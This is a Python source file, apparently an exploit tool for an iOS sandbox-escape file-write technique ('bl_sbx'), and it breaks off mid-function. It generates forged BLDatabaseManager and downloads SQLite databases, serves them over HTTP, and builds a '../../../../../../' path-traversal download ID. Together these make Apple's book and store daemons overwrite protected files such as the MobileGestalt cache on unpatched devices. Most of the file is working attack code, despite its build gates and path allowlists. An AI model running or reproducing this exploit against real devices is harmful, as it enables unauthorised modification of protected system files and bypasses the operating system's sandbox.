#!/usr/bin/env python3
"""Clean-room host tool for the bl_sbx daemon-trust file-write technique.

This implementation is written from behavioral observation of the public
writeups and reference material only. No upstream source code or binary
SQLite database assets are copied; every schema and template row is generated
programmatically in this file.

The host-side core (SQLite generation/patching, MobileGestalt validation and
rewriting, HTTP artifact server, safety gates, dry-run plans) uses only the
Python standard library. Device mode lazily imports pymobiledevice3.
"""

from __future__ import annotations

import argparse
import asyncio
import functools
import hashlib
import importlib
import ipaddress
import json
import math
import os
import plistlib
import posixpath
import queue
import re
import shutil
import socket
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import uuid
from datetime import datetime, timezone
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from types import SimpleNamespace
from urllib.parse import urlsplit

FIRST_PATCHED_BUILD = "23C5033h"
THINNING_PRODUCT_TYPE_KEY = "0+nc/Udy4WNG8S+Q7a/s1A"
SUCCESS_MARKER = "[Install-Mgr]: Marking download as [finished]"
FAILURE_MARKER_RE = re.compile(r"Install complete for download: \d+ result: Failed")

DEFAULT_TARGET = (
    "/private/var/containers/Shared/SystemGroup/"
    "systemgroup.com.apple.mobilegestaltcache/Library/Caches/"
    "com.apple.MobileGestalt.plist"
)
DEFAULT_MEDIA_ROOT = "/var/mobile/Media"
DEFAULT_ZURL = "https://example.com/robots.txt"
DEFAULT_PREPARE_PORT = 8080
DEFAULT_BUILD_VERSION = "23C5027f"
DEFAULT_PRODUCT_TYPE = "iPhone14,7"
DEFAULT_DOWNLOAD_ID_BASE = 6936249076851270150
DEFAULT_STORE_IDENTIFIER = 900000001

ALLOWED_TARGET_PREFIXES = (
    "/private/var/containers/Shared/SystemGroup/",
    "/private/var/mobile/",
    "/var/mobile/",
    "/private/var/db/eligibilityd/",
    "/private/var/preferences/FeatureFlags/",
)

DARWIN_SIGKILL = 9
DARWIN_SIGSTOP = 17
DARWIN_SIGCONT = 19

MAX_UUID_TIMEOUT = 120.0
MAX_FAILURE_TIMEOUT = 120.0
MAX_SUCCESS_TIMEOUT = 180.0
MAX_TUNNEL_TIMEOUT = 120.0

_UUID_RE = re.compile(
    r"^[0-9A-Fa-f]{8}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-"
    r"[0-9A-Fa-f]{4}-[0-9A-Fa-f]{12}$"
)
_BLDB_LOCAL_RE = re.compile(
    r"^/private/var/containers/Shared/SystemGroup/"
    r"([A-Za-z0-9][A-Za-z0-9._-]*)/Documents/BLDatabaseManager/"
    r"BLDatabaseManager\.sqlite(?:-shm|-wal)?$"
)
_BLDB_SUFFIX_RE = re.compile(r"BLDatabaseManager\.sqlite(-shm|-wal)?$")
_BUILD_RE = re.compile(r"^[0-9A-Za-z]{1,8}$")


class BlSbxError(Exception):
    """Base error for this tool."""


class ValidationError(BlSbxError):
    """Host-side input or artifact validation failed."""


class PlistValidationError(ValidationError):
    """MobileGestalt plist does not match the expected device identity."""


class UnsupportedBuildError(BlSbxError):
    """Device build is at or past the upstream-patched build."""


class DeviceDependencyError(BlSbxError):
    """pymobiledevice3 is required for device mode."""


class DeviceOperationError(BlSbxError):
    """A device-side operation failed."""


class SyslogTimeoutError(BlSbxError):
    """Bounded syslog wait expired."""


def log_message(message: str) -> None:
    print(f"[bl_sbx] {message}", file=sys.stderr, flush=True)


def validate_book_uuid(value: str) -> str:
    if not isinstance(value, str) or not _UUID_RE.fullmatch(value):
        raise ValidationError(
            "bookassetd SystemGroup UUID must be a standard UUID "
            f"(got {value!r})"
        )
    return value


def validate_target_path(path: str) -> str:
    if not isinstance(path, str) or not path:
        raise ValidationError("target path must be a non-empty string")
    if "\x00" in path or any(ord(ch) < 0x20 or ord(ch) == 0x7F for ch in path):
        raise ValidationError("target path contains control characters")
    if not path.startswith("/"):
        raise ValidationError("target path must be absolute")
    if "//" in path:
        raise ValidationError("target path must not contain empty components")
    parts = path.split("/")
    if any(part in ("", ".", "..") for part in parts[1:]):
        raise ValidationError(
            "target path must not contain '.', '..', or trailing separators"
        )
    normalized = posixpath.normpath(path)
    if normalized != path:
        raise ValidationError("target path is not normalized")
    if not any(
        normalized.startswith(prefix) and len(normalized) > len(prefix)
        for prefix in ALLOWED_TARGET_PREFIXES
    ):
        raise ValidationError(
            "target path is outside the allowed mobile-owned roots: "
            + ", ".join(ALLOWED_TARGET_PREFIXES)
        )
    return normalized


def validate_bind_host(host: str) -> str:
    if not isinstance(host, str) or not host or host != host.strip():
        raise ValidationError("HTTP bind host must be a non-empty IP literal")
    candidate = host[1:-1] if host.startswith("[") and host.endswith("]") else host
    try:
        address = ipaddress.ip_address(candidate)
    except ValueError as exc:
        raise ValidationError(
            "HTTP bind host must be an IP address literal, not a hostname "
            "or wildcard"
        ) from exc
    if address.is_unspecified or address.is_multicast:
        raise ValidationError(
            f"refusing to bind HTTP server to wildcard/multicast address {host!r}"
        )
    return str(address)


def make_server_url(host: str, port: int) -> str:
    bind_host = validate_bind_host(host)
    if not isinstance(port, int) or not 1 <= port <= 65535:
        raise ValidationError(f"HTTP port must be in 1..65535 (got {port!r})")
    url_host = f"[{bind_host}]" if ":" in bind_host else bind_host
    url = f"http://{url_host}:{port}/BLDatabaseManager.sqlite"
    return validate_server_url(url)


def validate_server_url(url: str) -> str:
    if not isinstance(url, str) or not url:
        raise ValidationError("server URL must be a non-empty string")
    if any(ord(ch) <= 0x20 or ord(ch) == 0x7F for ch in url):
        raise ValidationError("server URL contains whitespace/control characters")
    parsed = urlsplit(url)
    if parsed.scheme != "http":
        raise ValidationError("server URL must use http://")
    if parsed.username or parsed.password:
        raise ValidationError("server URL must not embed credentials")
    if parsed.query or parsed.fragment:
        raise ValidationError("server URL must not contain query/fragment")
    if parsed.path != "/BLDatabaseManager.sqlite":
        raise ValidationError("server URL path must be /BLDatabaseManager.sqlite")
    if not parsed.hostname:
        raise ValidationError("server URL must contain a host")
    try:
        port = parsed.port
    except ValueError as exc:
        raise ValidationError("server URL has an invalid port") from exc
    if port is None or not 1 <= port <= 65535:
        raise ValidationError("server URL must contain an explicit valid port")
    validate_bind_host(parsed.hostname)
    return url


def build_to_uint64(build: str) -> int:
    if not isinstance(build, str) or not _BUILD_RE.fullmatch(build):
        raise ValidationError(f"invalid BuildVersion {build!r}")
    raw = build.encode("ascii")[:8]
    value = 0
    for byte in raw:
        value = (value << 8) | byte
    for _ in range(len(raw), 8):
        value = (value << 8) | 0x7F
    return value


def is_build_supported(build: str) -> bool:
    return build_to_uint64(build) < build_to_uint64(FIRST_PATCHED_BUILD)


def parse_product_version(version: str | None) -> tuple[int, ...] | None:
    if not version:
        return None
    match = re.search(r"(\d+)(?:\.(\d+))?(?:\.(\d+))?", str(version))
    if not match:
        return None
    return tuple(int(part) for part in match.groups() if part is not None)


def check_safety_gates(
    build_version: str, product_version: str | None = None
) -> list[str]:
    if not isinstance(build_version, str) or not build_version:
        raise ValidationError("device BuildVersion is required")
    if not is_build_supported(build_version):
        raise UnsupportedBuildError(
            f"device BuildVersion {build_version} is not below the first "
            f"patched build {FIRST_PATCHED_BUILD}; refusing to run"
        )
    warnings: list[str] = []
    parsed = parse_product_version(product_version)
    if parsed is not None:
        padded = parsed + (0,) * (3 - len(parsed)) if len(parsed) < 3 else parsed
        if (18, 7, 5) <= padded[:3] < (19, 0, 0):
            warnings.append(
                f"iOS {product_version}: upstream support table lists 18.7.5+ "
                "as not supported. The build gate allows this build, but verify "
                "whether the fix was backported on your device."
            )
        if padded[:2] >= (26, 2):
            warnings.append(
                f"iOS {product_version}: upstream support table lists only "
                "26.2 beta 1 (23C5027f) as supported and 26.2+ as not supported. "
                "The build gate is authoritative; verify on your device."
            )
        if padded[:3] < (17, 4, 0):
            warnings.append(
                f"iOS {product_version}: upstream support starts at 17.4; "
                "this version is outside the tested range."
            )
    return warnings


def clamp_timeout(
    value: float | None, default: float, maximum: float, name: str
) -> float:
    if value is None:
        return float(default)
    try:
        parsed = float(value)
    except (TypeError, ValueError) as exc:
        raise ValidationError(f"{name} must be a number") from exc
    if not math.isfinite(parsed) or parsed <= 0:
        raise ValidationError(f"{name} must be a positive finite number")
    return min(parsed, float(maximum))


def _atomic_write_bytes(path: Path, data: bytes) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    temp = path.with_name(f".{path.name}.tmp-{os.getpid()}-{threading.get_ident()}")
    temp.write_bytes(data)
    os.replace(temp, path)


def _write_plist(path: Path, obj: object) -> bytes:
    data = plistlib.dumps(obj, fmt=plistlib.FMT_BINARY, sort_keys=True)
    _atomic_write_bytes(path, data)
    return data


def load_and_validate_mobilegestalt(
    plist_path: str | Path, build_version: str, product_type: str
) -> dict:
    if not isinstance(build_version, str) or not build_version:
        raise ValidationError("expected BuildVersion is required")
    if not isinstance(product_type, str) or not product_type:
        raise ValidationError("expected ProductType is required")
    try:
        with open(plist_path, "rb") as handle:
            contents = plistlib.load(handle)
    except Exception as exc:
        raise PlistValidationError(
            f"unable to parse MobileGestalt plist {plist_path}: {exc}"
        ) from exc
    return validate_mobilegestalt_object(contents, build_version, product_type)


def validate_mobilegestalt_object(
    contents: object, build_version: str, product_type: str
) -> dict:
    if not isinstance(contents, dict):
        raise PlistValidationError("MobileGestalt plist root must be a dictionary")
    cache_version = contents.get("CacheVersion")
    if cache_version != build_version:
        raise PlistValidationError(
            "MobileGestalt CacheVersion mismatch: "
            f"plist={cache_version!r}, device BuildVersion={build_version!r}"
        )
    cache_extra = contents.get("CacheExtra")
    if not isinstance(cache_extra, dict):
        raise PlistValidationError(
            "MobileGestalt CacheExtra is missing or is not a dictionary"
        )
    thinning = cache_extra.get(THINNING_PRODUCT_TYPE_KEY)
    if thinning != product_type:
        raise PlistValidationError(
            "MobileGestalt ThinningProductType mismatch: "
            f"plist={thinning!r}, device ProductType={product_type!r}"
        )
    return {
        "CacheVersion": cache_version,
        "ThinningProductType": thinning,
        "CacheExtraKeyCount": len(cache_extra),
    }


def rewrite_mobilegestalt(
    src_path: str | Path,
    dst_path: str | Path,
    build_version: str,
    product_type: str,
) -> dict:
    with open(src_path, "rb") as handle:
        contents = plistlib.load(handle)
    info = validate_mobilegestalt_object(contents, build_version, product_type)
    data = _write_plist(Path(dst_path), contents)
    info.update(
        {
            "source": str(src_path),
            "output": str(dst_path),
            "sha256": hashlib.sha256(data).hexdigest(),
            "template": False,
        }
    )
    return info


def make_template_mobilegestalt(
    dst_path: str | Path, build_version: str, product_type: str
) -> dict:
    contents = {
        "CacheVersion": build_version,
        "ProductType": product_type,
        "CacheExtra": {THINNING_PRODUCT_TYPE_KEY: product_type},
    }
    info = validate_mobilegestalt_object(contents, build_version, product_type)
    data = _write_plist(Path(dst_path), contents)
    info.update(
        {
            "source": None,
            "output": str(dst_path),
            "sha256": hashlib.sha256(data).hexdigest(),
            "template": True,
        }
    )
    return info


def build_itunes_metadata() -> dict:
    return {
        "itemName": "MobileGestalt Cache",
        "artistName": "bl_sbx cleanroom",
        "kind": "ebook",
        "version": "1.0",
    }


_DOWNLOADS_SCHEMA = """
CREATE TABLE application_id (
    effective_client_id INTEGER,
    bundle_id TEXT NOT NULL,
    UNIQUE (bundle_id)
);
CREATE TABLE asset (
    pid INTEGER,
    download_id INTEGER,
    asset_order INTEGER DEFAULT 0,
    asset_type TEXT,
    bytes_total INTEGER,
    url TEXT,
    local_path TEXT,
    destination_url TEXT,
    path_extension TEXT,
    retry_count INTEGER,
    http_method TEXT,
    initial_odr_size INTEGER,
    is_discretionary INTEGER DEFAULT 0,
    is_downloaded INTEGER DEFAULT 0,
    is_drm_free INTEGER DEFAULT 0,
    is_external INTEGER DEFAULT 0,
    is_hls INTEGER DEFAULT 0,
    is_local_cache_server INTEGER DEFAULT 0,
    is_zip_streamable INTEGER DEFAULT 0,
    processing_types INTEGER DEFAULT 0,
    video_dimensions TEXT,
    timeout_interval REAL,
    store_flavor TEXT,
    download_token INTEGER DEFAULT 0,
    blocked_reason INTEGER DEFAULT 0,
    avfoundation_blocked INTEGER DEFAULT 0,
    service_type INTEGER DEFAULT 0,
    protection_type INTEGER DEFAULT 0,
    store_download_key TEXT,
    etag TEXT,
    bytes_to_hash INTEGER,
    hash_type INTEGER DEFAULT 0,
    server_guid TEXT,
    file_protection TEXT,
    variant_id TEXT,
    hash_array BLOB,
    http_headers BLOB,
    request_parameters BLOB,
    body_data BLOB,
    body_data_file_path TEXT,
    sinfs_data BLOB,
    dpinfo_data BLOB,
    uncompressed_size INTEGER DEFAULT 0,
    url_session_task_id INTEGER DEFAULT -1,
    PRIMARY KEY (pid)
);
CREATE TABLE download (
    pid INTEGER,
    airplay_content_type TEXT,
    artist_name TEXT,
    artwork_is_prerendered INTEGER DEFAULT 0,
    artwork_template_name TEXT,
    auto_update_time INTEGER,
    beta_external_version_identifier INTEGER DEFAULT 0,
    bundle_id TEXT,
    bundle_version TEXT,
    cancel_if_duplicate INTEGER DEFAULT 0,
    cancel_on_failure INTEGER DEFAULT 0,
    cancel_url TEXT,
    client_id TEXT,
    collection_artist_name TEXT,
    collection_group_count INTEGER,
    collection_item_count INTEGER,
    collection_name TEXT,
    composer_name TEXT,
    diverted_job_id INTEGER,
    document_target_id TEXT,
    download_permalink TEXT,
    duet_transfer_type INTEGER DEFAULT 0,
    duration_in_ms INTEGER DEFAULT 0,
    effective_client_id INTEGER DEFAULT 0,
    enable_extensions INTEGER DEFAULT 0,
    episode_id TEXT,
    episode_sort_id INTEGER,
    handler_id INTEGER DEFAULT 0,
    has_4k INTEGER DEFAULT 0,
    has_dolby_vision INTEGER DEFAULT 0,
    has_hdr INTEGER DEFAULT 0,
    has_messages_extension INTEGER DEFAULT 0,
    hls_playlist_url TEXT,
    genre_name TEXT,
    index_in_collection INTEGER DEFAULT 0,
    index_in_collection_group INTEGER,
    is_automatic INTEGER DEFAULT 0,
    is_compilation INTEGER DEFAULT 0,
    is_device_based_vpp INTEGER DEFAULT 0,
    is_diverted INTEGER DEFAULT 0,
    is_explicit INTEGER DEFAULT 0,
    is_from_store INTEGER DEFAULT 0,
    is_hd INTEGER DEFAULT 0,
    is_hls INTEGER DEFAULT 0,
    is_premium INTEGER DEFAULT 0,
    is_private INTEGER DEFAULT 0,
    is_purchase INTEGER DEFAULT 0,
    is_redownload INTEGER DEFAULT 0,
    is_restore INTEGER DEFAULT 0,
    is_rental INTEGER DEFAULT 0,
    is_sample INTEGER DEFAULT 0,
    is_shared INTEGER DEFAULT 0,
    is_store_queued INTEGER DEFAULT 0,
    is_tv_template INTEGER DEFAULT 0,
    is_music_show INTEGER DEFAULT 0,
    kind TEXT,
    launch_prohibited INTEGER DEFAULT 0,
    library_id TEXT,
    loading_priority REAL,
    long_description TEXT,
    long_season_description TEXT,
    messages_artwork_url TEXT,
    network_name TEXT,
    order_key DOUBLE DEFAULT 0,
    order_seed INTEGER DEFAULT 0,
    override_audit_token_data BLOB,
    page_progression_direction TEXT,
    podcast_episode_guid TEXT,
    podcast_feed_url TEXT,
    podcast_type TEXT,
    policy_id INTEGER DEFAULT 0,
    priority INTEGER DEFAULT 0,
    preferred_asset_flavor TEXT,
    purchase_id INTEGER DEFAULT 0,
    rate_limit INTEGER,
    reason INTEGER DEFAULT 0,
    ref_app TEXT,
    ref_url TEXT,
    release_date INTEGER,
    release_year INTEGER,
    rental_id INTEGER,
    resource_timeout_interval REAL,
    season_number INTEGER,
    series_name TEXT,
    software_type TEXT,
    short_description TEXT,
    show_composer INTEGER DEFAULT 0,
    suppress_error_dialogs INTEGER NOT NULL DEFAULT 0,
    store_account_id INTEGER,
    store_account_name TEXT,
    store_artist_id INTEGER,
    store_cohort TEXT,
    store_collection_id INTEGER,
    store_composer_id INTEGER,
    store_download_key TEXT,
    store_front_id TEXT,
    store_genre_id INTEGER,
    store_item_id INTEGER,
    store_match_status INTEGER NOT NULL DEFAULT 0,
    store_publication_version INTEGER DEFAULT 0,
    store_preorder_id INTEGER,
    store_purchase_date INTEGER,
    store_redownload_parameters TEXT,
    store_redownload_status INTEGER NOT NULL DEFAULT 0,
    store_saga_id INTEGER,
    store_software_version_id INTEGER,
    store_transaction_id TEXT,
    store_url TEXT,
    store_xid TEXT,
    thumbnail_newsstand_binding_edge TEXT,
    thumbnail_newsstand_binding_type TEXT,
    thumbnail_url TEXT,
    timeout_interval REAL,
    timestamp INTEGER DEFAULT (strftime('%s', 'now')),
    title TEXT,
    transaction_id INTEGER DEFAULT 0,
    variant_id TEXT,
    work_name TEXT,
    PRIMARY KEY (pid)
);
CREATE TABLE download_policy (
    pid INTEGER,
    policy_data BLOB,
    PRIMARY KEY (pid)
);
CREATE TABLE download_state (
    pid INTEGER,
    download_id INTEGER,
    phase TEXT,
    is_restricted INTEGER DEFAULT 0,
    restore_state INTEGER DEFAULT 0,
    blocked_reason INTEGER NOT NULL DEFAULT 0,
    can_pause INTEGER DEFAULT 1,
    can_cancel INTEGER DEFAULT 1,
    can_prioritize INTEGER DEFAULT 1,
    is_server_finished INTEGER DEFAULT 0,
    has_restore_data INTEGER DEFAULT -1,
    last_odr_action INTEGER DEFAULT 0,
    restore_data_size INTEGER DEFAULT 0,
    store_queue_refresh_count INTEGER DEFAULT 0,
    did_restore_data INTEGER DEFAULT 0,
    auto_update_state INTEGER NOT NULL DEFAULT 0,
    download_error BLOB,
    restore_error BLOB,
    PRIMARY KEY (pid)
);
CREATE TABLE finished_download (
    pid INTEGER,
    finish_url TEXT,
    store_account_id INTEGER NOT NULL,
    store_item_id INTEGER,
    store_transaction_id TEXT,
    PRIMARY KEY (pid)
);
CREATE TABLE persistent_download (
    download_id INTEGER,
    manager_id INTEGER,
    PRIMARY KEY (download_id, manager_id)
);
CREATE TABLE persistent_manager (
    pid INTEGER,
    client_id TEXT,
    filters_external_downloads INTEGER DEFAULT 0,
    migration_version INTEGER DEFAULT 0,
    wake_up_on_finish INTEGER DEFAULT 0,
    persistence_id TEXT,
    PRIMARY KEY (pid)
);
CREATE TABLE persistent_manager_kind (
    pid INTEGER,
    manager_id INTEGER,
    download_kind TEXT,
    PRIMARY KEY (pid)
);
CREATE TABLE preorder (
    pid INTEGER,
    artist_name TEXT,
    kind TEXT,
    release_date INTEGER,
    release_date_string TEXT,
    store_account_id INTEGER,
    store_item_id INTEGER,
    store_preorder_id INTEGER,
    title TEXT,
    image_collection_data BLOB,
    PRIMARY KEY (pid)
);
CREATE TABLE canceled_preorder (
    pid INTEGER,
    store_account_id INTEGER NOT NULL DEFAULT 0,
    store_item_id INTEGER NOT NULL DEFAULT 0,
    PRIMARY KEY (pid)
);
CREATE TABLE client (
    pid INTEGER,
    audit_token_data BLOB,
    client_type INTEGER DEFAULT 0,
    client_id TEXT NOT NULL,
    PRIMARY KEY (pid),
    UNIQUE (client_id)
);
CREATE TABLE purchase (
    pid INTEGER,
    batch_id INTEGER DEFAULT 0,
    client_id INTEGER DEFAULT 0,
    order_id DOUBLE DEFAULT 0,
    state INTEGER DEFAULT 0,
    encoded_data BLOB,
    encoded_error BLOB,
    encoded_response BLOB,
    PRIMARY KEY (pid)
);
CREATE TABLE purchase_manager (
    pid INTEGER,
    client_id_header TEXT,
    manager_id TEXT,
    process_id TEXT,
    url_bag_type TEXT,
    PRIMARY KEY (pid)
);
CREATE TABLE application_workspace_state (
    pid INTEGER,
    bundle_id TEXT NOT NULL,
    download_id INTEGER,
    expected_phase TEXT NOT NULL DEFAULT 0,
    retry_count INTEGER NOT NULL DEFAULT 0,
    time_updated INTEGER NOT NULL DEFAULT 0,
    transaction_id INTEGER,
    PRIMARY KEY (pid),
    UNIQUE (bundle_id)
);
CREATE TABLE trnsaction (
    pid INTEGER,
    bundle_id TEXT,
    type INTEGER DEFAULT 0,
    PRIMARY KEY (pid)
);
"""


def build_asset_rows(
    book_uuid: str,
    host: str,
    port: int,
) -> list[dict]:
    validate_book_uuid(book_uuid)
    server_url = make_server_url(host, port)
    local_prefix = (
        f"/private/var/containers/Shared/SystemGroup/{book_uuid}/"
        "Documents/BLDatabaseManager/BLDatabaseManager.sqlite"
    )
    rows = []
    for index, suffix in enumerate(("", "-shm", "-wal")):
        rows.append(
            {
                "index": index,
                "suffix": suffix,
                "local_path": local_prefix + suffix,
                "url": server_url + suffix,
            }
        )
    return rows


def create_downloads_template(
    db_path: str | Path,
    *,
    download_id_base: int = DEFAULT_DOWNLOAD_ID_BASE,
    placeholder_uuid: str = "00000000-0000-0000-0000-000000000000",
    placeholder_url: str = "https://example.invalid/BLDatabaseManager.sqlite",
) -> dict:
    path = Path(db_path)
    path.parent.mkdir(parents=True, exist_ok=True)
    path.unlink(missing_ok=True)
    local_prefix = (
        f"/private/var/containers/Shared/SystemGroup/{placeholder_uuid}/"
        "Documents/BLDatabaseManager/BLDatabaseManager.sqlite"
    )
    connection = sqlite3.connect(str(path))
    try:
        connection.executescript(_DOWNLOADS_SCHEMA)
        cursor = connection.cursor()
        cursor.executemany(
            "INSERT INTO application_id (effective_client_id, bundle_id) "
            "VALUES (?, ?)",
            [
                (1, "com.apple.AppStore"),
                (3, "com.apple.iBooks"),
                (2, "com.apple.MobileStore"),
            ],
        )
        cursor.execute(
            "INSERT INTO client (pid, audit_token_data, client_type, client_id) "
            "VALUES (?, ?, ?, ?)",
            (1, sqlite3.Binary(bytes(32)), 1, "com.apple.MobileStore"),
        )
        cursor.execute(
            "INSERT INTO persistent_manager "
            "(pid, client_id, filters_external_downloads, migration_version, "
            "wake_up_on_finish, persistence_id) VALUES (?, ?, ?, ?, ?, ?)",
            (1, "atc", 1, 1, 0, "com.apple.atc"),
        )
        cursor.executemany(
            "INSERT INTO persistent_manager_kind (pid, manager_id, download_kind) "
            "VALUES (?, ?, ?)",
            [(10, 1, "book"), (11, 1, "ebook")],
        )
        download_ids = []
        asset_rows = []
        for index, suffix in enumerate(("", "-shm", "-wal")):
            download_id = int(download_id_base) + index
            download_ids.append(download_id)
            local_path = local_prefix + suffix
            url = placeholder_url + suffix
            asset_rows.append(
                {
                    "pid": download_id,
                    "download_id": download_id,
                    "local_path": local_path,
                    "url": url,
                }
            )
            cursor.execute(
                "INSERT INTO download (pid, client_id, kind, title, "
                "effective_client_id, is_from_store, is_store_queued, "
                "store_download_key, store_item_id, transaction_id) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
                (
                    download_id,
                    "com.apple.MobileStore",
                    "ebook",
                    "bl_sbx cleanroom asset",
                    2,
                    1,
                    1,
                    "",
                    index + 1,
                    0,
                ),
            )
            cursor.execute(
                "INSERT INTO asset (pid, download_id, asset_order, asset_type, "
                "url, local_path, path_extension, retry_count, http_method, "
                "is_external, timeout_interval, store_download_key, "
                "url_session_task_id) "
                "VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
                (
                    download_id,
                    download_id,
                    0,
                    "media",
                    url,
                    local_path,
                    "epub",
                    1,
                    "GET",
                    1,
                    15.0,
                    "",
                    1 if index == 0 else -1,
                ),
            )
        connection.commit()
    finally:
        connection.close()
    return {
        "db_path": str(path),
        "download_ids": download_ids,
        "asset_rows": asset_rows,
    }


def _bldb_suffix(value: str, *, is_url: bool = False) -> str:
    if not isinstance(value, str) or not value:
        raise ValidationError("empty BLDatabaseManager path/url in asset row")
    candidate = urlsplit(value).path if is_url else value
    if not is_url:
        if ".." in candidate.split("/"):
            raise ValidationError(
                f"asset local_path contains traversal component: {value!r}"
            )
        if not _BLDB_LOCAL_RE.fullmatch(candidate):
            raise ValidationError(
                f"asset local_path is not a BLDatabaseManager template path: "
                f"{value!r}"
            )
    match = _BLDB_SUFFIX_RE.search(candidate)
    if not match or not candidate.endswith(match.group(0)):
        raise ValidationError(
            f"asset {'url' if is_url else 'local_path'} has unexpected "
            f"BLDatabaseManager suffix: {value!r}"
        )
    return match.group(1) or ""


def patch_downloads_db(
    db_path: str | Path, book_uuid: str, server_url: str
) -> list[dict]:
    validate_book_uuid(book_uuid)
    validate_server_url(server_url)
    local_prefix = (
        f"/private/var/containers/Shared/SystemGroup/{book_uuid}/"
        "Documents/BLDatabaseManager/BLDatabaseManager.sqlite"
    )
    connection = sqlite3.connect(str(db_path))
    try:
        cursor = connection.cursor()
        try:
            cursor.execute(
                "SELECT pid, local_path, url FROM asset "
                "WHERE local_path LIKE ? OR url LIKE ?",
                (
                    "/private/var/containers/Shared/SystemGroup/%/"
                    "Documents/BLDatabaseManager/BLDatabaseManager.sqlite%",
                    "%/BLDatabaseManager.sqlite%",
                ),
            )
        except sqlite3.Error as exc:
            raise ValidationError(
                f"downloads DB is missing asset table: {exc}"
            ) from exc
        rows = cursor.fetchall()
        if not rows:
            raise ValidationError(
                "downloads DB contains no BLDatabaseManager asset rows to patch"
            )
        updated = []
        for pid, local_path, url in rows:
            if local_path is None or url is None:
                raise ValidationError(
                    f"asset row pid={pid} is missing local_path or url"
                )
            local_suffix = _bldb_suffix(local_path)
            url_suffix = _bldb_suffix(url, is_url=True)
            if local_suffix != url_suffix:
                raise ValidationError(
                    f"asset row pid={pid} has mismatched local_path/url suffix"
                )
            new_local = local_prefix + local_suffix
            new_url = server_url + url_suffix
            cursor.execute(
                "UPDATE asset SET local_path = ?, url = ? WHERE pid = ?",
                (new_local, new_url, pid),
            )
            updated.append(
                {
                    "pid": pid,
                    "local_path": new_local,
                    "url": new_url,
                    "suffix": local_suffix,
                }
            )
        connection.commit()
        return updated
    finally:
        connection.close()


_BLDB_SCHEMA = """
CREATE TABLE ZBLDOWNLOADPOLICYINFO (
    Z_PK INTEGER PRIMARY KEY,
    Z_ENT INTEGER,
    Z_OPT INTEGER,
    ZSTOREPLAYLISTIDENTIFIER INTEGER,
    ZPOLICYID VARCHAR,
    ZPOLICYDATA BLOB
);
CREATE TABLE Z_PRIMARYKEY (
    Z_ENT INTEGER PRIMARY KEY,
    Z_NAME VARCHAR,
    Z_SUPER INTEGER,
    Z_MAX INTEGER
);
CREATE TABLE Z_METADATA (
    Z_VERSION INTEGER PRIMARY KEY,
    Z_UUID VARCHAR(255),
    Z_PLIST BLOB
);
CREATE TABLE Z_MODELCACHE (Z_CONTENT BLOB);
CREATE TABLE "ZBLDOWNLOADINFO" (
    "Z_PK" INTEGER,
    "Z_ENT" INTEGER,
    "Z_OPT" INTEGER,
    "ZACCOUNTIDENTIFIER" INTEGER,
    "ZCLEANUPPENDING" INTEGER,
    "ZFAMILYACCOUNTIDENTIFIER" INTEGER,
    "ZISAUTOMATICDOWNLOAD" INTEGER,
    "ZISLOCALCACHESERVER" INTEGER,
    "ZISPURCHASE" INTEGER,
    "ZISRESTORE" INTEGER,
    "ZISSAMPLE" INTEGER,
    "ZISZIPSTREAMABLE" INTEGER,
    "ZNUMBEROFBYTESTOHASH" INTEGER,
    "ZPERSISTENTIDENTIFIER" INTEGER,
    "ZPUBLICATIONVERSION" INTEGER,
    "ZSERVERNUMBEROFBYTESTOHASH" INTEGER,
    "ZSIZE" INTEGER,
    "ZSTATE" INTEGER,
    "ZSTOREIDENTIFIER" INTEGER,
    "ZSTOREPLAYLISTIDENTIFIER" INTEGER,
    "ZLASTSTATECHANGETIME" TIMESTAMP,
    "ZPURCHASEDATE" TIMESTAMP,
    "ZSTARTTIME" TIMESTAMP,
    "ZARTISTNAME" VARCHAR,
    "ZARTWORKPATH" VARCHAR,
    "ZASSETPATH" VARCHAR,
    "ZBUYPARAMETERS" VARCHAR,
    "ZCANCELDOWNLOADURL" VARCHAR,
    "ZCLIENTIDENTIFIER" VARCHAR,
    "ZCOLLECTIONARTISTNAME" VARCHAR,
    "ZCOLLECTIONTITLE" VARCHAR,
    "ZDOWNLOADID" VARCHAR,
    "ZDOWNLOADKEY" VARCHAR,
    "ZENCRYPTIONKEY" VARCHAR,
    "ZEPUBRIGHTSPATH" VARCHAR,
    "ZFILEEXTENSION" VARCHAR,
    "ZGENRE" VARCHAR,
    "ZHASHTYPE" VARCHAR,
    "ZKIND" VARCHAR,
    "ZMD5HASHSTRINGS" VARCHAR,
    "ZORIGINALURL" VARCHAR,
    "ZPERMLINK" VARCHAR,
    "ZPLISTPATH" VARCHAR,
    "ZSALT" VARCHAR,
    "ZSUBTITLE" VARCHAR,
    "ZTHUMBNAILIMAGEURL" VARCHAR,
    "ZTITLE" VARCHAR,
    "ZTRANSACTIONIDENTIFIER" VARCHAR,
    "ZURL" VARCHAR,
    "ZRACGUID" BLOB,
    "ZDPINFO" BLOB,
    "ZSINFDATA" BLOB,
    "ZFILEATTRIBUTES" BLOB,
    PRIMARY KEY("Z_PK")
);
"""


def build_traversal_download_id(target_path: str) -> str:
    normalized = validate_target_path(target_path)
    return "../../../../../../" + normalized.lstrip("/")


def validate_zurl(zurl: str) -> str:
    if not isinstance(zurl, str) or not zurl:
        raise ValidationError("ZURL must be a non-empty string")
    if any(ord(ch) <= 0x20 or ord(ch) == 0x7F for ch in zurl):
        raise ValidationError("ZURL contains whitespace/control characters")
    parsed = urlsplit(zurl)
    if parsed.scheme not in ("http", "https") or not parsed.netloc:
        raise ValidationError("ZURL must be an absolute http(s) URL")
    return zurl


def validate_media_plist_path(path: str) -> str:
    if not isinstance(path, str) or not path.startswith("/"):
        raise ValidationError("media plist path must be absolute")
    if "\x00" in path or any(ord(ch) < 0x20 or ord(ch) == 0x7F for ch in path):
        raise ValidationError("media plist path contains control characters")
    if any(part in ("", ".", "..") for part in path.split("/")[1:]):
        raise ValidationError("media plist path must be normalized without '..'")
    if posixpath.normpath(path) != path:
        raise ValidationError("media plist path must be normalized")
    if not (
        path.startswith("/var/mobile/Media/")
        or path.startswith("/private/var/mobile/Media/")
    ):
        raise ValidationError("media plist path must live under Media")
    return path


def build_bldb_database(
    db_path: str | Path,
    target_path: str,
    media_plist_path: str,
    *,
    zurl: str = DEFAULT_ZURL,
    store_identifier: int = DEFAULT_STORE_IDENTIFIER,
